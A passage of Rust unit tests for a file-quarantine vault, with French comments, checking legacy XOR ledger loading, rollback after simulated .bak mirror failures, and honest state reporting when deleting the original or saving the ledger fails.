    fs::write(vault_dir.join(&quar_name), &quar_bytes).unwrap();

    let src_path = dir.join("legacy.txt");
    let sha = {
        use sha2::{Digest, Sha256};
        let mut h = Sha256::new();
        h.update(plaintext);
        hex::encode(h.finalize())
    };

    // Build a v1 JSON record (uses "xor_key_hex" and omits "vault_cipher")
    let legacy_json = serde_json::json!([
        {
            "id": id,
            "original_path": src_path.display().to_string(),
            "file_name": "legacy.txt",
            "size_bytes": plaintext.len(),
            "sha256": sha,
            "vault_file_name": quar_name,
            "xor_key_hex": hex::encode(key),
            "verdict": "Suspicious",
            "risk_score": 40,
            "primary_reason_fr": "Entree v1 test",
            "findings": [],
            "software_info": {
                "display_name": "Legacy",
                "publisher": "Test",
                "purpose_fr": "Test compatibilite",
                "replaceability": "PersonalOrUnique",
                "replacement_advice_fr": "Restaurer",
                "winget_id": null,
                "official_url": null,
                "local_donor_filenames": []
            },
            "state": "QuarantinedInVault",
            "action_notes_fr": "Legacy v1",
            "replacement_path": null,
            "created_at": "2026-01-01T00:00:00Z",
            "updated_at": "2026-01-01T00:00:00Z"
        }
    ]);
    fs::write(
        data_dir.join("quarantine_ledger.json"),
        serde_json::to_string_pretty(&legacy_json).unwrap(),
    )
    .unwrap();

    let vault = VaultManager::new(data_dir).expect("open legacy v1 ledger");
    let loaded = vault.get_entry(id).expect("entry loaded");
    assert_eq!(loaded.vault_cipher, "xor-v1");

    let dest = dir.join("legacy_restored.txt");
    vault
        .restore_from_vault(id, Some(&dest))
        .expect("restore legacy xor-v1");
    assert_eq!(fs::read(&dest).unwrap(), plaintext);

    let _ = fs::remove_dir_all(&dir);
}

#[test]
fn test_delete_vault_payload_preserves_blob_when_ledger_save_fails() {
    let dir = make_temp_test_dir("delete_ledger_fail");
    let vault = VaultManager::new(dir.join("fortress_data")).expect("vault init");
    let src = dir.join("a_purger.txt");
    fs::write(&src, b"Blob a ne pas supprimer avant persistance registre.").unwrap();

    let rep = analyze_file(
        &src,
        ScanOptions {
            use_defender_cli: false,
            compute_hashes_for_all: true,
            inspect_zip_contents: false,
        },
    );
    let entry = vault
        .quarantine_from_report(&rep, false, LedgerActionState::QuarantinedInVault, "test".into())
        .expect("quarantine ok");
    let blob_path = vault.vault_dir.join(entry.vault_file_name.as_ref().unwrap());
    assert!(blob_path.is_file());

    // Make ledger path a directory so save_ledger fails deterministically.
    fs::remove_file(&vault.ledger_path).unwrap();
    fs::create_dir_all(&vault.ledger_path).unwrap();

    let res = vault.delete_vault_payload_permanently(&entry.id);
    assert!(res.is_err(), "La purge doit échouer si le registre échoue");
    assert!(
        blob_path.is_file(),
        "Le fichier .quar doit rester présent si le registre n'a pas été enregistré"
    );
    let still = vault.get_entry(&entry.id).expect("entry still present");
    assert_eq!(still.state, LedgerActionState::QuarantinedInVault);
    assert!(still.vault_file_name.is_some());

    let _ = fs::remove_dir_all(&dir);
}

#[test]
fn test_mirror_failure_after_primary_executes_and_verifies_rollback() {
    let dir = make_temp_test_dir("mirror_rollback_ok");
    let data_dir = dir.join("fortress_data");
    let vault = VaultManager::new(data_dir.clone()).expect("vault init");

    let f1 = dir.join("premier.txt");
    let f2 = dir.join("second.txt");
    let bytes2 = b"Second fichier : rollback apres echec de mise a jour .bak.";
    fs::write(&f1, b"Premier fichier.").unwrap();
    fs::write(&f2, bytes2).unwrap();

    let opts = ScanOptions {
        use_defender_cli: false,
        compute_hashes_for_all: true,
        inspect_zip_contents: false,
    };
    let e1 = vault
        .quarantine_from_report(
            &analyze_file(&f1, opts),
            true,
            LedgerActionState::QuarantinedInVault,
            "q1".into(),
        )
        .expect("q1 ok");

    let rep2 = analyze_file(
        &f2,
        ScanOptions {
            use_defender_cli: false,
            compute_hashes_for_all: true,
            inspect_zip_contents: false,
        },
    );

    let mut calls = 0usize;
    let res = vault.quarantine_from_report_with_hooks(
        &rep2,
        true,
        LedgerActionState::QuarantinedInVault,
        "q2 mirror fail".into(),
        |target, tmp| {
            calls += 1;
            match calls {
                1 => crate::sanitizer::replace_file_atomically(target, tmp),
                2 => Err("erreur simulée miroir .bak".to_string()),
                3 => crate::sanitizer::replace_file_atomically(target, tmp),
                _ => panic!("Nombre inattendu d'appels au replacer : {calls}"),
            }
        },
        |p| fs::remove_file(p),
    );

    assert_eq!(calls, 3, "Le rollback réel sur primary doit être exécuté");
    assert!(res.is_err());
    assert_eq!(fs::read(&f2).unwrap(), bytes2, "f2 doit rester intact");

    let mem = vault.list_entries();
    assert_eq!(mem.len(), 1);
    assert_eq!(mem[0].id, e1.id);

    let primary_entries: Vec<crate::models::QuarantineEntry> =
        serde_json::from_str(&fs::read_to_string(&vault.ledger_path).unwrap()).unwrap();
    let bak_entries: Vec<crate::models::QuarantineEntry> = serde_json::from_str(
        &fs::read_to_string(data_dir.join("quarantine_ledger.json.bak")).unwrap(),
    )
    .unwrap();
    assert_eq!(primary_entries.len(), 1);
    assert_eq!(primary_entries[0].id, e1.id);
    assert_eq!(bak_entries.len(), 1);
    assert_eq!(bak_entries[0].id, e1.id);

    assert_eq!(
        fs::read_dir(&vault.vault_dir).unwrap().count(),
        1,
        "Le .quar de f2 doit être retiré après rollback vérifié"
    );

    let _ = fs::remove_dir_all(&dir);
}

#[test]
fn test_mirror_and_rollback_double_failure_keeps_blob_and_honest_state() {
    let dir = make_temp_test_dir("mirror_double_fail");
    let data_dir = dir.join("fortress_data");
    let vault = VaultManager::new(data_dir.clone()).expect("vault init");

    let f1 = dir.join("premier.txt");
    let f2 = dir.join("second.txt");
    let bytes2 = b"Second fichier : double echec miroir et rollback.";
    fs::write(&f1, b"Premier fichier.").unwrap();
    fs::write(&f2, bytes2).unwrap();

    let opts = ScanOptions {
        use_defender_cli: false,
        compute_hashes_for_all: true,
        inspect_zip_contents: false,
    };
    let _e1 = vault
        .quarantine_from_report(
            &analyze_file(&f1, opts),
            true,
            LedgerActionState::QuarantinedInVault,
            "q1".into(),
        )
        .expect("q1 ok");

    let rep2 = analyze_file(
        &f2,
        ScanOptions {
            use_defender_cli: false,
            compute_hashes_for_all: true,
            inspect_zip_contents: false,
        },
    );

    let mut calls = 0usize;
    let res = vault.quarantine_from_report_with_hooks(
        &rep2,
        true,
        LedgerActionState::QuarantinedInVault,
        "q2 double fail".into(),
        |target, tmp| {
            calls += 1;
            match calls {
                1 => crate::sanitizer::replace_file_atomically(target, tmp),
                2 => Err("erreur simulée miroir .bak".to_string()),
                3 => Err("erreur simulée rollback".to_string()),
                _ => panic!("Nombre inattendu d'appels au replacer : {calls}"),
            }
        },
        |p| fs::remove_file(p),
    );

    assert_eq!(calls, 3);
    assert!(res.is_err());
    assert_eq!(fs::read(&f2).unwrap(), bytes2, "f2 original doit rester intact");
    assert_eq!(
        fs::read_dir(&vault.vault_dir).unwrap().count(),
        2,
        "Le .quar de f2 ne doit PAS être supprimé si primary reste commité"
    );

    let mem_e2 = vault
        .list_entries()
        .into_iter()
        .find(|e| e.file_name == "second.txt")
        .expect("e2 doit rester en mémoire pour refléter primary");
    assert_eq!(mem_e2.state, LedgerActionState::BackedUpOriginalStillPresent);

    let primary_entries: Vec<crate::models::QuarantineEntry> =
        serde_json::from_str(&fs::read_to_string(&vault.ledger_path).unwrap()).unwrap();
    let disk_e2 = primary_entries
        .iter()
        .find(|e| e.id == mem_e2.id)
        .expect("e2 doit rester présent dans primary");
    assert_eq!(
        disk_e2.state,
        LedgerActionState::BackedUpOriginalStillPresent,
        "primary ne doit jamais annoncer QuarantinedInVault avant suppression effective"
    );
    drop(vault);

    // Reopening heals .bak from primary and allows full byte-for-byte restore of e2.
    let reopened = VaultManager::new(data_dir).expect("reopen heals .bak");
    let restored_f2 = dir.join("restored_second.txt");
    reopened
        .restore_from_vault(&mem_e2.id, Some(&restored_f2))
        .expect("restore e2 after double failure recovery");
    assert_eq!(fs::read(&restored_f2).unwrap(), bytes2);

    let _ = fs::remove_dir_all(&dir);
}

#[test]
fn test_quarantine_original_remove_failure_never_reports_quarantined_in_vault() {
    let dir = make_temp_test_dir("quar_remove_fail");
    let data_dir = dir.join("fortress_data");
    let vault = VaultManager::new(data_dir.clone()).expect("vault init");

    let f = dir.join("verrouille.txt");
    let original_bytes = b"Fichier verrouille impossible a supprimer du support.";
    fs::write(&f, original_bytes).unwrap();

    let rep = analyze_file(
        &f,
        ScanOptions {
            use_defender_cli: false,
            compute_hashes_for_all: true,
            inspect_zip_contents: false,
        },
    );

    let res = vault.quarantine_from_report_with_hooks(
        &rep,
        true,
        LedgerActionState::QuarantinedInVault,
        "test suppression echouee".into(),
        crate::sanitizer::replace_file_atomically,
        |_p| Err(std::io::Error::new(std::io::ErrorKind::PermissionDenied, "verrouillé")),
    );

    assert!(res.is_err());
    assert_eq!(
        fs::read(&f).expect("original file must remain"),
        original_bytes
    );

    let mem = vault.list_entries();
    assert_eq!(mem.len(), 1);
    assert_eq!(
        mem[0].state,
        LedgerActionState::BackedUpOriginalStillPresent,
        "Le statut mémoire ne doit jamais annoncer QuarantinedInVault si l'original existe encore"
    );

    let primary_entries: Vec<crate::models::QuarantineEntry> =
        serde_json::from_str(&fs::read_to_string(&vault.ledger_path).unwrap()).unwrap();
    let bak_entries: Vec<crate::models::QuarantineEntry> = serde_json::from_str(
        &fs::read_to_string(data_dir.join("quarantine_ledger.json.bak")).unwrap(),
    )
    .unwrap();
    assert_eq!(primary_entries[0].state, LedgerActionState::BackedUpOriginalStillPresent);
    assert_eq!(bak_entries[0].state, LedgerActionState::BackedUpOriginalStillPresent);

    let restored = dir.join("restored_verrouille.txt");
    vault
        .restore_from_vault(&mem[0].id, Some(&restored))
        .expect("vault copy must remain restorable");
    assert_eq!(fs::read(&restored).unwrap(), original_bytes);

    let _ = fs::remove_dir_all(&dir);
}
